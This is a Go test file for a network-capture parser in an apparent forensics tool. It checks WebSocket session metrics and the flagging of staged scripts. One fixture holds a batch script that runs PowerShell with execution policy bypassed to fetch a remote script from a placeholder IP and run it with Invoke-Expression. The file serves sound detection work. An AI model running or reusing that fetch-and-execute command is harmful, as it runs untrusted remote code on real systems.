package netcapture

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"strconv"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func buildTestWSFrame(fin bool, opcode byte, masked bool, maskKey [4]byte, payload []byte) []byte {
	var out bytes.Buffer
	b0 := opcode & 0x0F
	if fin {
		b0 |= 0x80
	}
	out.WriteByte(b0)

	var maskBit byte
	if masked {
		maskBit = 0x80
	}
	n := len(payload)
	switch {
	case n < 126:
		out.WriteByte(maskBit | byte(n))
	case n <= 0xFFFF:
		out.WriteByte(maskBit | 126)
		var ext [2]byte
		binary.BigEndian.PutUint16(ext[:], uint16(n))
		out.Write(ext[:])
	default:
		out.WriteByte(maskBit | 127)
		var ext [8]byte
		binary.BigEndian.PutUint64(ext[:], uint64(n))
		out.Write(ext[:])
	}
	if masked {
		out.Write(maskKey[:])
		mp := make([]byte, n)
		for i := 0; i < n; i++ {
			mp[i] = payload[i] ^ maskKey[i&3]
		}
		out.Write(mp)
	} else {
		out.Write(payload)
	}
	return out.Bytes()
}

func makeDeterministicEntropyBytes(n int) []byte {
	out := make([]byte, n)
	var x uint32 = 0x2468ACE1
	for i := 0; i < n; i++ {
		x ^= x << 13
		x ^= x >> 17
		x ^= x << 5
		out[i] = byte(x)
	}
	return out
}

func TestParse_WebSocketSessionEvents(t *testing.T) {
	// Session 1: IP literal destination host with high-entropy Base64 + JSON + 16-bit frame + Ping/Pong
	b64C2S := []byte(base64.StdEncoding.EncodeToString(makeDeterministicEntropyBytes(160))) // 16-bit extended length (>125)
	b64S2C := []byte(base64.StdEncoding.EncodeToString(makeDeterministicEntropyBytes(48)))  // 7-bit length
	jsonC2S := []byte(`{"op":"heartbeat","seq":1}`)
	binS2C := makeDeterministicEntropyBytes(180) // 16-bit binary frame

	ws1Frames := makeTestTCPFlow("10.0.0.50", "198.51.100.88", 57100, 8080, t0, []struct {
		fromClient bool
		dt         time.Duration
		payload    []byte
	}{
		{true, 10 * time.Millisecond, []byte(
			"GET /ws/beacon HTTP/1.1\r\n" +
				"Host: 198.51.100.88:8080\r\n" +
				"Upgrade: websocket\r\n" +
				"Connection: Upgrade\r\n" +
				"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n" +
				"Sec-WebSocket-Version: 13\r\n" +
				"Origin: http://198.51.100.88:8080\r\n" +
				"User-Agent: CustomAgent/2.0\r\n\r\n",
		)},
		{false, 20 * time.Millisecond, []byte(
			"HTTP/1.1 101 Switching Protocols\r\n" +
				"Upgrade: websocket\r\n" +
				"Connection: Upgrade\r\n" +
				"Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n",
		)},
		{true, 100 * time.Millisecond, buildTestWSFrame(true, 0x1, true, [4]byte{0x12, 0x34, 0x56, 0x78}, jsonC2S)},
		{false, 200 * time.Millisecond, buildTestWSFrame(true, 0x1, false, [4]byte{}, b64S2C)},
		{true, 500 * time.Millisecond, buildTestWSFrame(true, 0x1, true, [4]byte{0x9a, 0xbc, 0xde, 0xf0}, b64C2S)},
		{false, 800 * time.Millisecond, buildTestWSFrame(true, 0x2, false, [4]byte{}, binS2C)},
		{true, 1020 * time.Millisecond, buildTestWSFrame(true, 0x9, true, [4]byte{0x01, 0x02, 0x03, 0x04}, []byte("ok"))},
	})

	// Session 2: Domain hostname destination (dst_is_ip_literal must be "false")
	ws2Frames := makeTestTCPFlow("10.0.0.51", "203.0.113.90", 57101, 80, t0.Add(5*time.Second), []struct {
		fromClient bool
		dt         time.Duration
		payload    []byte
	}{
		{true, 10 * time.Millisecond, []byte(
			"GET /realtime HTTP/1.1\r\n" +
				"Host: stream.example.com\r\n" +
				"Upgrade: websocket\r\n" +
				"Connection: Upgrade\r\n" +
				"Origin: https://app.example.com\r\n\r\n",
		)},
		{false, 20 * time.Millisecond, []byte(
			"HTTP/1.1 101 Switching Protocols\r\n" +
				"Upgrade: websocket\r\n" +
				"Connection: Upgrade\r\n\r\n",
		)},
		{true, 50 * time.Millisecond, buildTestWSFrame(true, 0x1, true, [4]byte{0xaa, 0xbb, 0xcc, 0xdd}, []byte("hello"))},
		{false, 120 * time.Millisecond, buildTestWSFrame(true, 0x1, false, [4]byte{}, []byte("world"))},
	})

	var all []frame
	all = append(all, ws1Frames...)
	all = append(all, ws2Frames...)

	events := parse(t, all)

	// Verify unique SourceReference across all events
	seenRef := map[string]bool{}
	for _, ev := range events {
		if seenRef[ev.SourceReference] {
			t.Errorf("duplicate SourceReference %q", ev.SourceReference)
		}
		seenRef[ev.SourceReference] = true
	}

	// Verify HTTP 101 web_request events are still emitted
	webs := ofType(events, model.EventWebRequest)
	if len(webs) != 2 {
		t.Fatalf("got %d web_request events, want 2 (HTTP 101 upgrades)", len(webs))
	}
	if webs[0].Extra["http_status"] != "101" || webs[0].Extra["http_uri"] != "/ws/beacon" {
		t.Errorf("unexpected HTTP 101 web_request extras: %v", webs[0].Extra)
	}

	// Verify WebSocketSession events
	wsEvents := ofType(events, model.EventWebSocketSession)
	if len(wsEvents) != 2 {
		t.Fatalf("got %d websocket_session events, want 2", len(wsEvents))
	}

	e0 := wsEvents[0]
	if e0.ArtifactType != model.ArtifactNetworkCapture {
		t.Errorf("ArtifactType=%q, want %q", e0.ArtifactType, model.ArtifactNetworkCapture)
	}
	if !e0.Timestamp.Equal(t0.Add(20 * time.Millisecond)) {
		t.Errorf("Timestamp=%v, want %v", e0.Timestamp, t0.Add(20*time.Millisecond))
	}
	if e0.NetworkSource != "10.0.0.50" || e0.NetworkDest != "198.51.100.88" || e0.NetworkDestPort != 8080 {
		t.Errorf("endpoints %s -> %s:%d", e0.NetworkSource, e0.NetworkDest, e0.NetworkDestPort)
	}
	if e0.FilePath == "" {
		t.Errorf("FilePath must be populated")
	}

	wantC2SBytes := strconv.Itoa(len(jsonC2S) + len(b64C2S) + 2)
	wantS2CBytes := strconv.Itoa(len(b64S2C) + len(binS2C))
	for k, want := range map[string]string{
		"evidence_clock":       "capture",
		"protocol":             "websocket",
		"http_host":            "198.51.100.88:8080",
		"http_uri":             "/ws/beacon",
		"ws_origin":            "http://198.51.100.88:8080",
		"user_agent":           "CustomAgent/2.0",
		"ws_frames_c2s":        "3",
		"ws_frames_s2c":        "2",
		"ws_bytes_c2s":         wantC2SBytes,
		"ws_bytes_s2c":         wantS2CBytes,
		"ws_text_frames":       "3",
		"ws_binary_frames":     "1",
		"ws_control_frames":    "1",
		"ws_base64_frames":     "2",
		"ws_json_frames":       "1",
		"ws_first_c2s_preview": string(jsonC2S),
		"ws_first_s2c_preview": string(b64S2C),
		"ws_duration_ms":       "1000",
		"dst_is_ip_literal":    "true",
	} {
		if e0.Extra[k] != want {
			t.Errorf("e0 Extra[%s]=%q, want %q", k, e0.Extra[k], want)
		}
	}
	if e0.Extra["capture_file"] == "" {
		t.Errorf("e0 Extra[capture_file] must be set")
	}
	entC2S, err1 := strconv.ParseFloat(e0.Extra["ws_entropy_c2s"], 64)
	entS2C, err2 := strconv.ParseFloat(e0.Extra["ws_entropy_s2c"], 64)
	if err1 != nil || err2 != nil || entC2S < 4.5 || entS2C < 5.5 {
		t.Errorf("unexpected entropies c2s=%q s2c=%q", e0.Extra["ws_entropy_c2s"], e0.Extra["ws_entropy_s2c"])
	}

	e1 := wsEvents[1]
	if e1.Extra["dst_is_ip_literal"] != "false" {
		t.Errorf("e1 dst_is_ip_literal=%q, want false for domain host", e1.Extra["dst_is_ip_literal"])
	}
	if e1.Extra["http_host"] != "stream.example.com" || e1.Extra["ws_origin"] != "https://app.example.com" {
		t.Errorf("e1 metadata: host=%q origin=%q", e1.Extra["http_host"], e1.Extra["ws_origin"])
	}
	if e1.Extra["ws_first_c2s_preview"] != "hello" || e1.Extra["ws_first_s2c_preview"] != "world" {
		t.Errorf("e1 previews: %q / %q", e1.Extra["ws_first_c2s_preview"], e1.Extra["ws_first_s2c_preview"])
	}
}

func TestParse_PlaintextHTTPScriptStaging(t *testing.T) {
	scriptBody := "@echo off\r\npowershell.exe -NoProfile -ExecutionPolicy Bypass -Command \"iwr http://198.51.100.40/next.ps1 | Invoke-Expression\"\r\n"
	req1 := []byte("GET /stage.bat HTTP/1.1\r\nHost: 198.51.100.40:8080\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
	resp1 := []byte(fmt.Sprintf(
		"HTTP/1.1 200 OK\r\nContent-Type: application/x-msdos-program\r\nContent-Length: %d\r\n\r\n%s",
		len(scriptBody), scriptBody,
	))

	// Benign HTML page for negative check
	htmlBody := "<html><body>Welcome to the portal.</body></html>"
	req2 := []byte("GET /index.html HTTP/1.1\r\nHost: portal.example.com\r\n\r\n")
	resp2 := []byte(fmt.Sprintf(
		"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n%s",
		len(htmlBody), htmlBody,
	))

	var all []frame
	all = append(all, makeTestTCPFlow("10.0.0.60", "198.51.100.40", 58100, 8080, t0, []struct {
		fromClient bool
		dt         time.Duration
		payload    []byte
	}{
		{true, 10 * time.Millisecond, req1},
		{false, 20 * time.Millisecond, resp1},
	})...)
	all = append(all, makeTestTCPFlow("10.0.0.60", "203.0.113.40", 58101, 80, t0.Add(time.Second), []struct {
		fromClient bool
		dt         time.Duration
		payload    []byte
	}{
		{true, 10 * time.Millisecond, req2},
		{false, 20 * time.Millisecond, resp2},
	})...)

	events := parse(t, all)
	webs := ofType(events, model.EventWebRequest)
	if len(webs) != 2 {
		t.Fatalf("got %d web_request events, want 2", len(webs))
	}

	e0 := webs[0]
	for k, want := range map[string]string{
		"http_uri":     "/stage.bat",
		"uri":          "/stage.bat",
		"http_host":    "198.51.100.40:8080",
		"filename":     "stage.bat",
		"content_type": "application/x-msdos-program",
		"bytes":        strconv.Itoa(len(scriptBody)),
		"http_status":  "200",
		"status":       "200",
	} {
		if e0.Extra[k] != want {
			t.Errorf("e0 Extra[%s]=%q, want %q", k, e0.Extra[k], want)
		}
	}
	if !strings.Contains(e0.Extra["body_preview"], "powershell.exe -NoProfile") {
		t.Errorf("e0 body_preview=%q, want powershell.exe -NoProfile", e0.Extra["body_preview"])
	}
	for _, tok := range []string{"powershell", "iwr", "invoke-expression"} {
		if !strings.Contains(e0.Extra["script_indicators"], tok) {
			t.Errorf("e0 script_indicators=%q, missing %q", e0.Extra["script_indicators"], tok)
		}
	}

	e1 := webs[1]
	if e1.Extra["body_preview"] != "" || e1.Extra["script_indicators"] != "" {
		t.Errorf("benign HTML must not emit script preview/indicators: preview=%q ind=%q", e1.Extra["body_preview"], e1.Extra["script_indicators"])
	}
}
